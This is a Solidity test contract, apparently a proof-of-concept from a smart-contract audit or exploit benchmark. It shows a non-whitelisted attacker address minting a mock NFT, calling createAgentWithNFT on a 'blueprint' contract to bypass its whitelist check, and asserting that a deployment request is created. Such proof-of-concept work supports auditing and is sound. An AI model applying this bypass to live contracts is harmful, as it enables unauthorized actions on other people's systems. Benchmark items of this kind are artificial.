// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        uint256 tokenId = 4242;

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, tokenId);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes32 pid = keccak256("attacker-project");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "base64Proposal",
            address(0),
            "https://example.com",
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker became whitelisted");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "no deployment request created"
        );
    }
}
